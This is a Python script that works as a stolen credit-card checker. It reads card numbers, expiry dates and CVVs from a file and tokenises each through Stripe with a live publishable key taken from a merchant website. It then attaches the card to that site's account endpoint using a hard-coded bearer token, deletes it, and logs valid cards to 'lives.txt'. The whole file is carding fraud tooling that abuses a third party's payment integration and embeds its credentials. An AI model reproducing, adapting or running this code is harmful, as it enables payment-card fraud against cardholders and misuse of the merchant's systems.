import requests

def check_card(crd):
    crd = crd.strip()
    
    try:
        cn, mm, yy, cvv = crd.replace('/', '|').split('|')[:4]
    except:
        return 'err'
    
    headers = {
        'authority': 'api.stripe.com',
        'accept': 'application/json',
        'accept-language': 'en-AI,en-GB;q=0.9,en-US;q=0.8,en;q=0.7,ar;q=0.6',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://js.stripe.com',
        'referer': 'https://js.stripe.com/',
        'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-site',
        'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
    }

    data = f'guid=26197762-7dca-4875-9d09-b2889902ef3674c19c&muid=42942d95-24b7-4997-b727-ee102baf37a89b3d5a&sid=ddbcc76c-bb1b-457e-85de-4edd95d295736da5db&referrer=https%3A%2F%2Fwww.webfinery.com&time_on_page=46810&card[number]={cn}&card[cvc]={cvv}&card[exp_month]={mm}&card[exp_year]={yy}&card[address_zip]=10080&payment_user_agent=stripe.js%2F7f2f5e81db%3B+stripe-js-v3%2F7f2f5e81db%3B+card-element&key=pk_live_T3Zzell1TkOibDhuiYDkt2ia'
    
    try:
        response = requests.post('https://api.stripe.com/v1/tokens', headers=headers, data=data)
        token_id = response.json()['id']
    except:
        return 'err_stripe_token'
    
    headers = {
        'authority': 'app.webfinery.com',
        'accept': 'application/json, text/plain, */*',
        'accept-language': 'en-AI,en-GB;q=0.9,en-US;q=0.8,en;q=0.7,ar;q=0.6',
        'authorization': 'Bearer eyJhbGciOiJIUzUxMiJ9.eyJzdWIiOiJzZUBzZS0zeC54eXoiLCJhdXRoIjoiUk9MRV9VU0VSIiwiZXhwIjoxNzU4MzI3OTE1fQ.PFOZgK63btXKS-d5yUhg9QCjRge39mwjo6fXc4mVF_pO_AYzgCAJNuECIa9nieT_KCYFwYUi1GcW0I9S8LMHNA',
        'content-type': 'application/json;charset=UTF-8',
        'origin': 'https://www.webfinery.com',
        'referer': 'https://www.webfinery.com/',
        'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-site',
        'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
    }
    
    json_data = {'token': token_id}
    
    try:
        response = requests.post('https://app.webfinery.com/api/cards', headers=headers, json=json_data)
        
        if response.status_code == 200:
            requests.delete('https://app.webfinery.com/api/cards', headers=headers)
            with open('lives.txt', 'a') as f:
                f.write(crd + '\n')
            return 'live'
        else:
            try:
                resp = response.json()
                msg = resp.get('description', str(resp))
                if ':' in msg:
                    msg = msg.split(':')[1].strip()
                return msg
            except:
                return response.text or 'unknown_error'
                
    except Exception as e:
        return f'request_error: {str(e)}'

def process_card_file(filename):
    try:
        with open(filename, 'r') as f:
            cards = f.readlines()
        
        results = []
        for card in cards:
            result = check_card(card)
            results.append((card.strip(), result))
            print(f"{card.strip()} -> {result}")
        
        return results
    except FileNotFoundError:
        print(f"Error: File '{filename}' not found")
        return []
    except Exception as e:
        print(f"Error processing file: {str(e)}")
        return []